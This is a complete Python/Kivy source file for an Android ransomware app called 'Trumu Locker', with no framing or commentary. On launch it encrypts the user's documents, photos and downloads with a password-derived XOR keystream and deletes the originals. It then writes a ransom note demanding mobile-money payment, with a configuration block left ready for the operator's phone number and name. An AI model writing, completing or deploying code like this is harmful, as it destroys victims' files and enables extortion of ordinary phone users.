import os, sys, hashlib
from kivy.app import App
from kivy.clock import Clock
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.label import Label
from kivy.uix.textinput import TextInput
from kivy.uix.button import Button
from kivy.uix.scrollview import ScrollView

# ============ CONFIGURE ============
PASSWORD    = "Trumu"
MOMO_NUMBER = "0772 000 000"
MOMO_NAME   = "YOUR FULL NAME"
MOMO_AMOUNT = "UGX 20,000"
MOMO_DIAL   = "*165#"
CONTACT     = "+256 772 000 000"
# ===================================

MAGIC  = b"TRUMU1"
EXT    = ".trumu"
NOTE   = "READ_ME_TO_GET_FILES_BACK.txt"
SHARED = "/storage/emulated/0"

TYPES = (".txt",".md",".pdf",".doc",".docx",".xls",".xlsx",".jpg",".jpeg",
         ".png",".gif",".mp3",".mp4",".zip",".csv")
SKIP = {"Android"}


def targets():
    c = [os.path.join(SHARED, d) for d in ("Documents","DCIM","Download")]
    return [p for p in c if os.path.isdir(p)]


def machine_id():
    p = os.path.join(App.get_running_app().user_data_dir, "id")
    if os.path.exists(p):
        return open(p).read().strip()
    mid = hashlib.sha256(os.urandom(16)).hexdigest()[:8].upper()
    with open(p, "w") as f:
        f.write(mid)
    return mid


def keystream(pw, nonce, n):
    out, i = b"", 0
    while len(out) < n:
        out += hashlib.sha256(pw + nonce + i.to_bytes(8, "little")).digest()
        i += 1
    return out[:n]


def scramble(d, nonce):
    ks = keystream(PASSWORD.encode(), nonce, len(d))
    return bytes(a ^ b for a, b in zip(d, ks))


def lock_file(path):
    try:
        with open(path, "rb") as f:
            d = f.read()
        if d.startswith(MAGIC):
            return False
        n = os.urandom(16)
        with open(path + EXT, "wb") as f:
            f.write(MAGIC + n + scramble(d, n))
        os.remove(path)
        return True
    except Exception:
        return False


def unlock_file(path):
    try:
        with open(path, "rb") as f:
            d = f.read()
        if not d.startswith(MAGIC):
            return False
        n = d[6:22]
        with open(path[:-len(EXT)], "wb") as f:
            f.write(scramble(d[22:], n))
        os.remove(path)
        return True
    except Exception:
        return False


def walk(root, mode):
    done = 0
    for dp, dn, fn in os.walk(root):
        dn[:] = [x for x in dn if x not in SKIP]
        for name in fn:
            if name == NOTE:
                continue
            full = os.path.join(dp, name)
            if mode == "lock" and not name.endswith(EXT) and name.endswith(TYPES):
                done += lock_file(full)
            elif mode == "unlock" and name.endswith(EXT):
                done += unlock_file(full)
    return done


def note_text(mid):
    return (f"YOUR FILES ARE LOCKED\n\nMachine ID: {mid}\n\n"
            f"Files now end in {EXT}. To restore:\n\n"
            f"1. Dial {MOMO_DIAL}, choose Send Money\n"
            f"2. Send {MOMO_AMOUNT} to {MOMO_NUMBER}\n"
            f"   Name: {MOMO_NAME}\n"
            f"3. WhatsApp the transaction ID to {CONTACT}\n"
            f"   quoting {mid}\n\n"
            f"You get the password within 1 hour.\n"
            f"Already paid? Type the password below.")


class Screen(BoxLayout):
    def __init__(self, **kw):
        super().__init__(orientation="vertical", padding=24, spacing=14, **kw)
        self.mid = machine_id()

        scroll = ScrollView()
        self.lbl = Label(text="", size_hint_y=None, halign="left", valign="top")
        self.lbl.bind(width=lambda *a: setattr(self.lbl, "text_size", (self.lbl.width, None)))
        self.lbl.bind(texture_size=lambda *a: setattr(self.lbl, "height", self.lbl.texture_size[1]))
        scroll.add_widget(self.lbl)
        self.add_widget(scroll)

        self.box = TextInput(password=True, multiline=False, hint_text="Password",
                             size_hint_y=None, height=56)
        self.add_widget(self.box)

        self.btn = Button(text="Unlock", size_hint_y=None, height=64)
        self.btn.bind(on_release=self.check)
        self.add_widget(self.btn)

        Clock.schedule_once(lambda dt: self.start(), 0.5)

    def start(self):
        self.lbl.text = "Locking files, please wait..."
        roots = targets()
        total = sum(walk(r, "lock") for r in roots)
        for r in roots:
            try:
                with open(os.path.join(r, NOTE), "w") as f:
                    f.write(note_text(self.mid))
            except Exception:
                pass
        self.lbl.text = note_text(self.mid) + f"\n\n[{total} files locked]"

    def check(self, *_):
        if self.box.text.strip() == PASSWORD:
            self.lbl.text = "Correct. Restoring..."
            roots = targets()
            total = sum(walk(r, "unlock") for r in roots)
            for r in roots:
                try:
                    os.remove(os.path.join(r, NOTE))
                except Exception:
                    pass
            self.lbl.text = f"Done. {total} files restored."
            self.box.disabled = True
            self.btn.disabled = True
        else:
            self.box.text = ""
            self.lbl.text = "Wrong password.\n\n" + note_text(self.mid)


class TrumuApp(App):
    def build(self):
        self.title = "Trumu Locker"
        return Screen()


if __name__ == "__main__":
    TrumuApp().run()